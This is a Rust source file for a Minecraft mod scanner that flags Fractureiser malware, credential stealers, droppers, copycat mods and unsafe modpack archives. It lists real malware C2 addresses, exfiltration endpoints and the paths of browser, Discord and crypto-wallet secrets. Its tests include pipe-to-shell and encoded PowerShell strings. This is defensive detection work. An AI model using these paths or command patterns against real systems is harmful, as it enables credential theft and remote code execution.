//! Static security scanner for Minecraft mod `.jar` files.
//!
//! Protects against:
//! - Fractureiser (2023 CurseForge/Bukkit supply-chain outbreak) indicators and known C2 endpoints
//! - Token / session / credential stealers (Discord webhooks, Telegram bots, browser/launcher credential paths)
//! - Hidden droppers / remote code execution (`Runtime.exec` / `ProcessBuilder` paired with PowerShell, startup persistence, or remote URLs)
//! - Impostor / copycat mods on CurseForge (low-download clones impersonating famous mods)
//! - Modrinth SHA-1 authenticity check (distinguishes verified Modrinth builds from unknown/modified `.jar` files)

pub mod audit;
use serde_json::{json, Value};
use sha1_smol::Sha1;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashSet};
use std::io::Read;
use std::path::Path;

#[derive(serde::Serialize, serde::Deserialize, Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum RiskLevel {
    Safe,
    Warning,
    Critical,
}

impl RiskLevel {
    pub fn as_str(&self) -> &'static str {
        match self {
            RiskLevel::Safe => "safe",
            RiskLevel::Warning => "warning",
            RiskLevel::Critical => "critical",
        }
    }
    pub fn label_pt(&self) -> &'static str {
        match self {
            RiskLevel::Safe => "Seguro",
            RiskLevel::Warning => "Atenção",
            RiskLevel::Critical => "Perigo (possível malware)",
        }
    }
}

#[derive(serde::Serialize, serde::Deserialize, Clone, Debug)]
pub struct SecurityFinding {
    pub level: RiskLevel,
    pub code: String,
    pub message: String,
}

#[derive(Clone, Debug)]
pub struct JarSecurityReport {
    pub filename: String,
    pub sha1: String,
    pub sha256: String,
    pub level: RiskLevel,
    pub verified_modrinth: bool,
    pub modrinth_project: Option<String>,
    pub findings: Vec<SecurityFinding>,
}

impl JarSecurityReport {
    pub fn virustotal_url(&self) -> String {
        format!("https://www.virustotal.com/gui/file/{}", self.sha256)
    }

    pub fn to_json(&self) -> Value {
        json!({
            "filename": self.filename,
            "sha1": self.sha1,
            "sha256": self.sha256,
            "risk": self.level.as_str(),
            "riskLabel": self.level.label_pt(),
            "verifiedModrinth": self.verified_modrinth,
            "modrinthProject": self.modrinth_project,
            "virusTotalUrl": self.virustotal_url(),
            "findings": self.findings.iter().map(|f| json!({
                "level": f.level.as_str(),
                "code": f.code,
                "message": f.message,
            })).collect::<Vec<_>>(),
        })
    }
}

#[derive(Clone, Debug)]
pub struct PackSecurityReport {
    pub scanned_count: usize,
    pub safe_count: usize,
    pub warning_count: usize,
    pub critical_count: usize,
    pub verified_modrinth_count: usize,
    pub items: Vec<JarSecurityReport>,
    pub summary: String,
}

impl PackSecurityReport {
    pub fn to_json(&self) -> Value {
        let flagged: Vec<Value> = self
            .items
            .iter()
            .filter(|i| i.level != RiskLevel::Safe)
            .map(|i| i.to_json())
            .collect();
        json!({
            "scannedCount": self.scanned_count,
            "safeCount": self.safe_count,
            "warningCount": self.warning_count,
            "criticalCount": self.critical_count,
            "verifiedModrinthCount": self.verified_modrinth_count,
            "summary": self.summary,
            "flagged": flagged,
        })
    }
}

/// Known Fractureiser (stage 0/1/2) & Minecraft malware C2 hosts/IPs/artifacts.
const KNOWN_MALWARE_IOCS: &[(&str, &str)] = &[
    ("85.217.144.130", "IP conhecido de comando do malware Fractureiser"),
    ("107.189.3.101", "IP conhecido de comando do malware Fractureiser"),
    ("95.214.27.172", "IP conhecido do malware Fractureiser"),
    ("files.skyrage.de", "domínio conhecido do malware Fractureiser (skyrage)"),
    ("skyrage.de", "domínio conhecido do malware Fractureiser (skyrage)"),
    ("libwebgl64.jar", "payload conhecido do malware Fractureiser (libWebGL64.jar)"),
    ("microsoft-edge-update.jar", "payload suspeito conhecido de malware em mods"),
    ("dev/neko/", "pacote Java conhecido do malware Fractureiser (dev.neko)"),
];

/// Exfiltration endpoints commonly abused by Minecraft token/session stealers.
const EXFIL_ENDPOINTS: &[(&str, &str)] = &[
    ("discord.com/api/webhooks/", "webhook do Discord embutido no código (típico de ladrão de conta/token)"),
    ("discordapp.com/api/webhooks/", "webhook do Discord embutido no código (típico de ladrão de conta/token)"),
    ("api.telegram.org/bot", "envio para bot do Telegram embutido no código (típico de vazamento de dados)"),
];

/// Things a Minecraft mod has no reason to touch: browser passwords, Discord tokens, crypto
/// wallets and Windows start-up persistence. Any of these is treated as malware.
const STRONG_SYSTEM_TARGETS: &[(&str, &str)] = &[
    ("bravesoftware/brave-browser/user data", "acesso aos dados do Brave"),
    ("microsoft/edge/user data", "acesso aos dados do Edge"),
    ("default/network/cookies", "leitura de cookies de sessão"),
    ("logins.json", "leitura das senhas do Firefox"),
    ("key4.db", "acesso às chaves do Firefox"),
    ("wallet.dat", "acesso a uma carteira de criptomoedas"),
    ("electrum/wallets", "acesso a carteiras Electrum"),
    ("exodus/exodus.wallet", "acesso à carteira Exodus"),
    ("nkbihfbeogaeaoehlefnkodbefgpgknn", "acesso à extensão MetaMask"),
    ("discordcanary/local storage/leveldb", "acesso a tokens do Discord Canary"),
    ("discordptb/local storage/leveldb", "acesso a tokens do Discord PTB"),
    ("dqw4w9wgxcq:", "procura por tokens protegidos do Discord"),
    (r"\google\chrome\user data", "acesso aos dados/senhas do navegador Google Chrome"),
    ("google/chrome/user data", "acesso aos dados/senhas do navegador Google Chrome"),
    (r"\microsoft\edge\user data", "acesso aos dados/senhas do navegador Edge"),
    (r"\default\login data", "leitura do arquivo de senhas salvas do navegador (Login Data)"),
    ("default/login data", "leitura do arquivo de senhas salvas do navegador (Login Data)"),
    (r"\discord\local storage\leveldb", "acesso aos tokens locais do Discord"),
    ("discord/local storage/leveldb", "acesso aos tokens locais do Discord"),
    (r"\exodus\exodus.wallet", "acesso à carteira de criptomoedas Exodus"),
    (r"currentversion\run", "tentativa de iniciar junto com o Windows (Registro)"),
    (r"microsoft\windows\start menu\programs\startup", "tentativa de gravar na pasta Inicializar do Windows"),
];

/// Account files that only account-switcher mods should read: a warning alone, malware when
/// the same mod also sends data out.
const ACCOUNT_FILES: &[(&str, &str)] = &[
    ("launcher_accounts.json", "lê o arquivo de contas/tokens do Minecraft Launcher"),
    ("launcher_accounts_microsoft_store.json", "lê o arquivo de contas/tokens do Minecraft Launcher"),
    ("tlauncherprofiles.json", "lê o arquivo de contas do TLauncher"),
    ("prismlauncher/accounts.json", "lê as contas salvas do Prism Launcher"),
];

/// Popular mods frequently targeted by fake/malicious clones on CurseForge.
const POPULAR_CLONE_TARGETS: &[(&str, &str)] = &[
    ("sodium", "jellysquid3"),
    ("iris", "coderbot"),
    ("create", "simibubi"),
    ("jei", "mezz"),
    ("just enough items", "mezz"),
    ("ftb quests", "ftb"),
    ("journeymap", "techbrew"),
    ("waystones", "blaytheninth"),
    ("applied energistics 2", "technicianlp"),
    ("xaero", "xaero96"),
    ("litematica", "masady"),
    ("lithium", "jellysquid3"),
    ("optifine", "sp614x"),
    ("alex's mobs", "sbom_xela"),
    ("sophisticated backpacks", "p3pp3rf1y"),
];

pub(crate) fn hash_file(path: &Path) -> Result<(String, String), String> {
    let mut f = std::fs::File::open(path).map_err(|e| e.to_string())?;
    let mut sha1 = Sha1::new();
    let mut sha256 = Sha256::new();
    let mut buf = [0u8; 32 * 1024];
    loop {
        let n = f.read(&mut buf).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        sha1.update(&buf[..n]);
        sha256.update(&buf[..n]);
    }
    Ok((sha1.digest().to_string(), format!("{:x}", sha256.finalize())))
}

/// What one archive scan has found so far (shared with the jars nested inside it).
struct ScanState {
    findings: Vec<SecurityFinding>,
    seen: HashSet<String>,
    remote_loader: bool,
    utility_class_with_net: bool,
}

impl ScanState {
    fn push(&mut self, level: RiskLevel, code: &str, message: String) {
        if self.seen.insert(code.to_string()) {
            self.findings.push(SecurityFinding { level, code: code.to_string(), message });
        }
    }
}

/// Inspect a single `.jar` archive statically for malware indicators, token stealers, and hidden droppers.
/// Dangerous combinations only count when they sit in the same class file, so an ordinary update
/// checker in one class and an "open folder" button in another don't look like a virus together.
pub fn scan_jar(path: &Path) -> JarSecurityReport {
    let filename = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    let (sha1, sha256) = hash_file(path).unwrap_or_default();
    let mut st = ScanState { findings: vec![], seen: HashSet::new(), remote_loader: false, utility_class_with_net: false };
    match std::fs::File::open(path) {
        Err(e) => st.push(RiskLevel::Warning, "open_failed", format!("Não foi possível abrir o arquivo para análise: {e}")),
        Ok(file) => match zip::ZipArchive::new(file) {
            Ok(mut za) => scan_archive(&mut za, "", &mut st, 0),
            Err(_) => st.push(RiskLevel::Warning, "invalid_zip", "Arquivo não é um .jar/ZIP válido.".into()),
        },
    }
    if st.remote_loader {
        st.push(
            RiskLevel::Warning,
            "remote_classloader",
            "Carrega código da internet enquanto roda (URLClassLoader com endereço web). Confira se o mod é o oficial.".into(),
        );
    }
    if st.utility_class_with_net {
        st.push(RiskLevel::Critical, "fractureiser_heuristic", "Padrão clássico do Fractureiser (classe Utility escondida com rede/execução).".into());
    }
    let findings = st.findings;
    let level = findings.iter().map(|f| f.level).max().unwrap_or(RiskLevel::Safe);
    JarSecurityReport { filename, sha1, sha256, level, verified_modrinth: false, modrinth_project: None, findings }
}

fn scan_archive<R: Read + std::io::Seek>(za: &mut zip::ZipArchive<R>, prefix: &str, st: &mut ScanState, depth: u8) {
    for i in 0..za.len() {
        let Ok(mut entry) = za.by_index(i) else { continue };
        let name = format!("{prefix}{}", entry.name());
        let name_l = name.to_ascii_lowercase();
        let shown = short_entry(&name);

        if name_l.ends_with(".ps1") || name_l.ends_with(".vbs") || name_l.ends_with(".scr") || name_l.ends_with(".hta") {
            st.push(RiskLevel::Critical, "embedded_script", format!("Contém script do Windows escondido no .jar ({shown}) — mods de Minecraft não trazem isso."));
        } else if name_l.ends_with(".exe") || name_l.ends_with(".bat") || name_l.ends_with(".cmd") {
            st.push(
                RiskLevel::Warning,
                "embedded_executable",
                format!("Traz um programa do Windows dentro do .jar ({shown}). Poucos mods precisam disso; confira se é o oficial."),
            );
        }
        for (ioc, desc) in KNOWN_MALWARE_IOCS {
            if name_l.contains(ioc) {
                st.push(RiskLevel::Critical, ioc, format!("Assinatura de malware detectada ({shown}): {desc}."));
            }
        }

        // Jars inside the jar (jar-in-jar libraries): scan them too, one level deep.
        if name_l.ends_with(".jar") && depth == 0 && entry.size() <= 16 * 1024 * 1024 {
            let mut buf = Vec::with_capacity(entry.size() as usize);
            if entry.read_to_end(&mut buf).is_ok() {
                if let Ok(mut inner) = zip::ZipArchive::new(std::io::Cursor::new(buf)) {
                    scan_archive(&mut inner, &format!("{name}!/"), st, depth + 1);
                }
            }
            continue;
        }

        let should_scan = name_l.ends_with(".class")
            || name_l.ends_with(".json")
            || name_l.ends_with(".toml")
            || name_l.ends_with(".js")
            || name_l.ends_with(".ps1") || name_l.ends_with(".bat") || name_l.ends_with(".command")
            || name_l.ends_with(".sh")
            || name_l.ends_with(".txt");
        if !should_scan || entry.size() > 512 * 1024 {
            continue;
        }
        let mut buf = Vec::with_capacity((entry.size() as usize).min(512 * 1024));
        if entry.read_to_end(&mut buf).is_err() {
            continue;
        }
        let ascii_l = ascii_strings_lower(&buf);

        for (ioc, desc) in KNOWN_MALWARE_IOCS {
            if ascii_l.contains(ioc) {
                st.push(RiskLevel::Critical, ioc, format!("Indicador de malware em {shown}: {desc}."));
            }
        }
        let mut exfil = false;
        for (ep, desc) in EXFIL_ENDPOINTS {
            if ascii_l.contains(ep) {
                exfil = true;
                st.push(RiskLevel::Warning, ep, format!("Em {shown}: {desc}. Mods de chat/Discord usam isso de propósito; confira se é o caso."));
            }
        }
        let normalized = ascii_l.replace('\\', "/");
        if ascii_l.contains("frombase64string") || ((ascii_l.contains("powershell") || ascii_l.contains("pwsh"))
            && ascii_l.split_whitespace().any(|s| matches!(s,"-enc"|"-encodedcommand"|"-enco"))) {
            st.push(RiskLevel::Critical,"encoded_shell",format!("Em {shown}: comando codificado do PowerShell."));
        }
        if (ascii_l.contains("curl ") || ascii_l.contains("wget ")) && ascii_l.split('|').skip(1)
            .filter_map(|s|s.split_whitespace().next()).any(|s| matches!(s,"bash"|"sh"|"/bin/bash"|"/bin/sh")) {
            st.push(RiskLevel::Critical,"download_shell",format!("Em {shown}: envia um download diretamente ao interpretador de comandos."));
        }
        for (cp, desc) in STRONG_SYSTEM_TARGETS {
            if ascii_l.contains(cp) || (!cp.contains('\\') && normalized.contains(cp)) {
                st.push(RiskLevel::Critical, cp, format!("Acesso suspeito ao sistema em {shown}: {desc}."));
            }
        }
        let mut account = false;
        for (cp, desc) in ACCOUNT_FILES {
            if ascii_l.contains(cp) {
                account = true;
                st.push(RiskLevel::Warning, cp, format!("Em {shown}: {desc} (normal só em mods de troca de conta)."));
            }
        }

        if name_l.ends_with(".class") {
            let exec = ascii_l.contains("java/lang/processbuilder") || ascii_l.contains("java/lang/runtime") && ascii_l.contains("exec");
            let shell = ascii_l.contains("powershell") || ascii_l.contains("cmd.exe") || ascii_l.contains("wscript") || ascii_l.contains("cscript");
            let has_url = ascii_l.contains("http://") || ascii_l.contains("https://");
            let net = ascii_l.contains("java/net/httpurlconnection") || ascii_l.contains("java/net/http/httpclient") || ascii_l.contains("openstream");
            let remote_loader = ascii_l.contains("java/net/urlclassloader") && has_url;
            st.remote_loader |= remote_loader;
            if account && (exfil || net) {
                st.push(
                    RiskLevel::Critical,
                    "account_stealer",
                    format!("Em {shown}: lê o arquivo de contas do launcher E envia dados pela internet — comportamento de ladrão de conta."),
                );
            }
            if exec && shell && (net || remote_loader) && has_url {
                st.push(
                    RiskLevel::Critical,
                    "shell_exec",
                    format!("Em {shown}: baixa algo da internet e executa comandos do sistema (PowerShell/cmd) no mesmo trecho — comportamento de vírus que instala outros programas."),
                );
            } else if exec && shell {
                st.push(
                    RiskLevel::Warning,
                    "shell_exec_local",
                    format!("Em {shown}: executa comandos do sistema (cmd/PowerShell). Alguns mods fazem isso para abrir pastas ou links; confira se o mod é o oficial."),
                );
            }
            let base = name_l.rsplit('/').next().unwrap_or("");
            if base == "utility.class" && (name_l.contains("neko") || name_l.contains("skyrage") || name_l.contains("system")) && (exec || net) {
                st.utility_class_with_net = true;
            }
        }
    }
}

/// Inspect the central directory before reading manifests or writing any pack files.
pub fn validate_archive_safety(zip_path: &Path) -> Result<Vec<SecurityFinding>, String> {
    let file = std::fs::File::open(zip_path).map_err(|e| e.to_string())?;
    let mut zip = zip::ZipArchive::new(file).map_err(|_| "Arquivo de modpack inválido.")?;
    let mut remaining = 8u64 * 1024 * 1024 * 1024;
    let mut findings = Vec::new();
    if zip.len() > 150_000 {
        return Err("O modpack contém arquivos demais.".into());
    }
    let mut roots = vec![
        "overrides/".into(),
        "client-overrides/".into(),
        "server-overrides/".into(),
    ];
    if let Ok(manifest) = zip.by_name("manifest.json") {
        let mut buf = Vec::new();
        manifest
            .take(8 * 1024 * 1024 + 1)
            .read_to_end(&mut buf)
            .map_err(|_| "Manifesto inválido.")?;
        if buf.len() > 8 * 1024 * 1024 {
            return Err("Manifesto grande demais.".into());
        }
        if let Ok(v) = serde_json::from_slice::<Value>(&buf) {
            if let Some(folder) = v["overrides"].as_str() {
                roots.push(format!("{}/", folder.trim().trim_matches('/').to_lowercase()));
            }
        }
    }
    for i in 0..zip.len() {
        let mut entry = zip.by_index(i).map_err(|_| "Entrada do modpack inválida.")?;
        let name = entry.name().replace('\\', "/").to_ascii_lowercase();
        if entry.is_symlink()
            || name.starts_with('/')
            || name.contains([':', '\0'])
            || name
                .split('/')
                .any(|p| p.trim_end() == ".." || p.eq_ignore_ascii_case(".packpilot-backups"))
        {
            return Err("Importação bloqueada. O arquivo contém um caminho inseguro ou um link.".into());
        }
        let size = entry.size();
        remaining = remaining
            .checked_sub(size)
            .ok_or("O modpack passa de 8 GiB descompactado.")?;
        if size > 1024 * 1024 && size > entry.compressed_size().saturating_mul(500) {
            return Err("Importação bloqueada por taxa de compressão extrema.".into());
        }
        if name == "modrinth.index.json" && size > 32 * 1024 * 1024 {
            return Err("Índice de modpack grande demais.".into());
        }
        if !roots.iter().any(|root| name.starts_with(root)) || entry.is_dir() {
            continue;
        }
        let mut magic = [0; 4];
        if size >= 4 {
            entry
                .read_exact(&mut magic)
                .map_err(|_| "Arquivo incompleto no modpack.")?;
        }
        let native = magic.starts_with(b"MZ") || magic == *b"\x7fELF" || magic == [0xcf, 0xfa, 0xed, 0xfe];
        if native
            || [
                ".exe", ".ps1", ".bat", ".cmd", ".vbs", ".scr", ".hta", ".sh", ".command", ".dll", ".so", ".dylib",
            ]
            .iter()
            .any(|ext| name.trim_end_matches([' ', '.']).ends_with(ext))
        {
            findings.push(SecurityFinding {
                level: RiskLevel::Critical,
                code: "override_executable".into(),
                message: format!(
                    "Executável ou script na pasta de substituições do pack: {}",
                    short_entry(&name)
                ),
            });
        }
    }
    Ok(findings)
}

/// Limit actual decompression as well as the advertised size. Never install partial bytes.
pub(crate) fn extract_override(
    entry: &mut zip::read::ZipFile<'_, std::fs::File>,
    dest: &Path,
) -> Result<(), String> {
    let parent = dest.parent().ok_or("Destino inválido.")?;
    let mut tmp = tempfile::NamedTempFile::new_in(parent).map_err(|e| e.to_string())?;
    let size = entry.size();
    let written = std::io::copy(&mut entry.take(size.saturating_add(1)), &mut tmp).map_err(|e| e.to_string())?;
    if written != size {
        return Err("Tamanho divergente na extração do modpack.".into());
    }
    tmp.persist(dest).map_err(|e| e.to_string())?;
    Ok(())
}

pub(crate) fn require_safe_pack(path: &Path) -> Result<(), String> {
    if let Some(f) = validate_archive_safety(path)?.first() {
        return Err(format!("Importação bloqueada. {}", f.message));
    }
    Ok(())
}

/// Evaluate CurseForge listing metadata for fake/impostor mod red flags (copycat uploads).
pub fn evaluate_curseforge_listing_risk(name: &str, slug: &str, authors: &[String], downloads: u64, date_created: &str) -> Vec<SecurityFinding> {
    let mut out = Vec::new();
    let name_l = name.to_ascii_lowercase();
    let slug_l = slug.to_ascii_lowercase();
    let authors_l: Vec<String> = authors.iter().map(|a| a.to_ascii_lowercase()).collect();

    if downloads < 5_000 {
        for (pop_name, expected_author) in POPULAR_CLONE_TARGETS {
            let matches_name = name_l == *pop_name || name_l.starts_with(&format!("{pop_name} ")) || slug_l == pop_name.replace(' ', "-");
            let author_matches = authors_l.iter().any(|a| a.contains(expected_author));
            if matches_name && !author_matches {
                out.push(SecurityFinding {
                    level: RiskLevel::Critical,
                    code: "impostor_clone".into(),
                    message: format!(
                        "Alerta de possível cópia falsa no CurseForge: \"{name}\" tem apenas {downloads} downloads e autor diferente do oficial ({expected_author})."
                    ),
                });
                break;
            }
        }
    }

    if downloads < 250 {
        let created_note = if date_created.is_empty() { String::new() } else { format!(" (criado em {date_created})") };
        out.push(SecurityFinding {
            level: RiskLevel::Warning,
            code: "very_low_downloads".into(),
            message: format!("Projeto com pouquíssimos downloads ({downloads}) no CurseForge{created_note} — confira o autor antes de instalar."),
        });
    }
    out
}

/// Scan every `.jar` (and `.jar.disabled`) in a profile's `mods/` folder, plus batch-verify
/// SHA-1 hashes against Modrinth (`POST /v2/version_files`) to flag unverified/tampered jars.
pub fn scan_mods_folder(mods_dir: &Path) -> PackSecurityReport {
    let mut jars: Vec<std::path::PathBuf> = std::fs::read_dir(mods_dir)
        .map(|rd| {
            rd.flatten()
                .map(|e| e.path())
                .filter(|p| {
                    let n = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
                    p.is_file() && (n.ends_with(".jar") || n.ends_with(".jar.disabled"))
                })
                .collect()
        })
        .unwrap_or_default();
    jars.sort();

    // Several jars at once (one per processor core); big packs have hundreds of mods.
    let workers = std::thread::available_parallelism().map(|n| n.get()).unwrap_or(4).clamp(1, 12);
    let next = std::sync::atomic::AtomicUsize::new(0);
    let slots: Vec<std::sync::Mutex<Option<JarSecurityReport>>> = jars.iter().map(|_| std::sync::Mutex::new(None)).collect();
    std::thread::scope(|s| {
        for _ in 0..workers {
            s.spawn(|| loop {
                let i = next.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                if i >= jars.len() {
                    break;
                }
                let rep = scan_jar(&jars[i]);
                if let Ok(mut slot) = slots[i].lock() {
                    *slot = Some(rep);
                }
            });
        }
    });
    let mut items: Vec<JarSecurityReport> = slots.into_iter().filter_map(|m| m.into_inner().ok().flatten()).collect();

    // Batch-check SHA-1 hashes against Modrinth API so official Modrinth mods get a verified badge
    let sha1_list: Vec<String> = items.iter().filter(|i| !i.sha1.is_empty()).map(|i| i.sha1.clone()).collect();
    let verified_map = verify_hashes_on_modrinth(&sha1_list);
    for item in &mut items {
        if let Some(proj) = verified_map.get(&item.sha1) {
            item.verified_modrinth = true;
            item.modrinth_project = Some(proj.clone());
        }
    }

    // Sort: Critical first, Warning second, then Safe
    items.sort_by(|a, b| b.level.cmp(&a.level).then_with(|| a.filename.to_lowercase().cmp(&b.filename.to_lowercase())));

    let scanned_count = items.len();
    let critical_count = items.iter().filter(|i| i.level == RiskLevel::Critical).count();
    let warning_count = items.iter().filter(|i| i.level == RiskLevel::Warning).count();
    let safe_count = items.iter().filter(|i| i.level == RiskLevel::Safe).count();
    let verified_modrinth_count = items.iter().filter(|i| i.verified_modrinth).count();

    let summary = if scanned_count == 0 {
        "Nenhum mod encontrado nessa pasta para verificar.".into()
    } else if critical_count > 0 {
        format!(
            "ALERTA: {critical_count} mod(s) com sinais críticos de malware/roubo de dados (de {scanned_count} verificados). Remova ou confira no VirusTotal imediatamente!"
        )
    } else if warning_count > 0 {
        format!(
            "Nenhum malware conhecido encontrado em {scanned_count} mod(s), mas há {warning_count} aviso(s) para revisar ({verified_modrinth_count} autenticados no Modrinth)."
        )
    } else {
        format!(
            "Tudo limpo! {scanned_count} mod(s) analisados sem sinais de Fractureiser, webhooks de roubo ou executáveis ocultos ({verified_modrinth_count} autenticados pelo hash oficial no Modrinth)."
        )
    };

    PackSecurityReport {
        scanned_count,
        safe_count,
        warning_count,
        critical_count,
        verified_modrinth_count,
        items,
        summary,
    }
}

/// Batch query Modrinth `POST /v2/version_files` for SHA-1 verification (non-fatal if offline).
fn verify_hashes_on_modrinth(hashes: &[String]) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    for chunk in hashes.chunks(200) {
        let body = json!({ "hashes": chunk, "algorithm": "sha1" });
        let Ok(resp) = crate::http::agent(25)
            .post("https://api.modrinth.com/v2/version_files")
            .set("Accept", "application/json")
            .send_json(body)
        else {
            continue;
        };
        let Ok(Value::Object(map)) = resp.into_json::<Value>() else { continue };
        for (h, v) in map {
            let proj = v["project_id"].as_str().unwrap_or("modrinth").to_string();
            out.insert(h.to_ascii_lowercase(), proj);
        }
    }
    out
}

/// Keep printable ASCII bytes (lowercased), turning non-printable separators into spaces so
/// bytecode constant-pool UTF-8 strings can be matched reliably and quickly.
fn ascii_strings_lower(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len().min(512 * 1024));
    for &b in bytes {
        if (0x20..=0x7E).contains(&b) {
            out.push((b as char).to_ascii_lowercase());
        } else if !out.ends_with(' ') {
            out.push(' ');
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn make_jar(path: &Path, files: &[(&str, &[u8])]) {
        let f = std::fs::File::create(path).unwrap();
        let mut zw = zip::ZipWriter::new(f);
        for (name, content) in files {
            zw.start_file(*name, zip::write::SimpleFileOptions::default()).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }

    #[test]
    fn flags_fractureiser_webhook_and_clean_jars() {
        let dir = std::env::temp_dir().join(format!("packpilot-sec-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let clean = dir.join("sodium-clean.jar");
        make_jar(&clean, &[("fabric.mod.json", br#"{"id":"sodium"}"#), ("net/caffeinemc/Sodium.class", b"\xCA\xFE\xBA\xBEhello world")]);
        let r_clean = scan_jar(&clean);
        assert_eq!(r_clean.level, RiskLevel::Safe);
        assert!(r_clean.findings.is_empty());

        let bad = dir.join("fake-stealer.jar");
        make_jar(
            &bad,
            &[(
                "com/evil/Stealer.class",
                b"\xCA\xFE\xBA\xBEhttps://discord.com/api/webhooks/12345/abc launcher_accounts.json",
            )],
        );
        let r_bad = scan_jar(&bad);
        assert_eq!(r_bad.level, RiskLevel::Critical);
        assert!(r_bad.findings.len() >= 2);

        let frac = dir.join("fractureiser-copy.jar");
        make_jar(&frac, &[("dev/neko/Utility.class", b"\xCA\xFE\xBA\xBEhttp://85.217.144.130:8080/dl")]);
        let r_frac = scan_jar(&frac);
        assert_eq!(r_frac.level, RiskLevel::Critical);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn shell_and_credential_indicators() {
        let tmp=tempfile::tempdir().unwrap();
        let p=tmp.path().join("test.jar");
        for text in ["PowerShell -enc dummy","pwsh FromBase64String","wget example | sh","curl example |bash","wallet.dat",r"DiscordCanary\Local Storage\leveldb","key4.db"] {
            make_jar(&p,&[("Test.class",text.as_bytes())]);
            assert_eq!(scan_jar(&p).level,RiskLevel::Critical,"{text}");
        }
    }

    #[test]
    fn archive_paths_limits_and_scripts(){
        let tmp=tempfile::tempdir().unwrap();
        let p=tmp.path().join("test.mrpack");
        for name in ["../x","overrides/../a","/root",r"a\..\b","C:/test",r"\\server\file"] {
            make_jar(&p,&[(name,b"x")]);
            assert!(validate_archive_safety(&p).is_err(),"{name}");
        }
        make_jar(&p,&[("a",b"x"),("b",b"x"),("c",b"x")]);
        let mut bytes=std::fs::read(&p).unwrap();
        for i in 0..bytes.len()-28 {
            if bytes[i..i+4]==[80,75,1,2] {
                bytes[i+24..i+28].copy_from_slice(&3_000_000_000u32.to_le_bytes());
                bytes[i+20..i+24].copy_from_slice(&10_000_000u32.to_le_bytes());
            }
        }
        std::fs::write(&p,bytes).unwrap();
        assert!(validate_archive_safety(&p).unwrap_err().contains("8 GiB"));
        make_jar(&p,&[("ok.txt",&vec![0;2*1024*1024])]);
        assert!(validate_archive_safety(&p).unwrap_err().contains("compressão"));
        for ext in ["exe","ps1","bat","vbs","scr","hta","sh","command","dll","so","dylib"]{
            make_jar(&p,&[(&format!("Client-overrides/test.{ext}"),b"x")]);
            assert!(require_safe_pack(&p).is_err());
        }
        make_jar(&p,&[("overrides/data.bin",b"\x7fELF")]);
        assert!(require_safe_pack(&p).is_err());
        make_jar(&p,&[("manifest.json",br#"{"overrides":"custom"}"#),("custom/test.exe",b"x")]);
        assert!(require_safe_pack(&p).is_err());
        make_jar(&p,&[("overrides/config/a.json",b"{}")]);
        assert!(require_safe_pack(&p).is_ok());
    }

    #[test]
    fn flags_impostor_curseforge_clones() {
        let fake = evaluate_curseforge_listing_risk("Sodium", "sodium-new", &["randomguy99".into()], 42, "2026-12-01");
        assert!(fake.iter().any(|f| f.level == RiskLevel::Critical && f.code == "impostor_clone"));

        let official = evaluate_curseforge_listing_risk("Sodium", "sodium", &["jellysquid3".into()], 50_000_000, "2020-07-01");
        assert!(official.is_empty());
    }
}

/// Keep a long path inside a jar readable: only the file name (and the nested jar it sits in).
fn short_entry(name: &str) -> String {
    let parts: Vec<&str> = name.split('/').filter(|s| !s.is_empty()).collect();
    match parts.len() {
        0 => name.to_string(),
        1 => parts[0].to_string(),
        _ => {
            let file = parts[parts.len() - 1];
            match parts.iter().find(|p| p.to_ascii_lowercase().ends_with(".jar!")) {
                Some(j) => format!("{} › {file}", j.trim_end_matches('!')),
                None => format!("…/{file}"),
            }
        }
    }
}
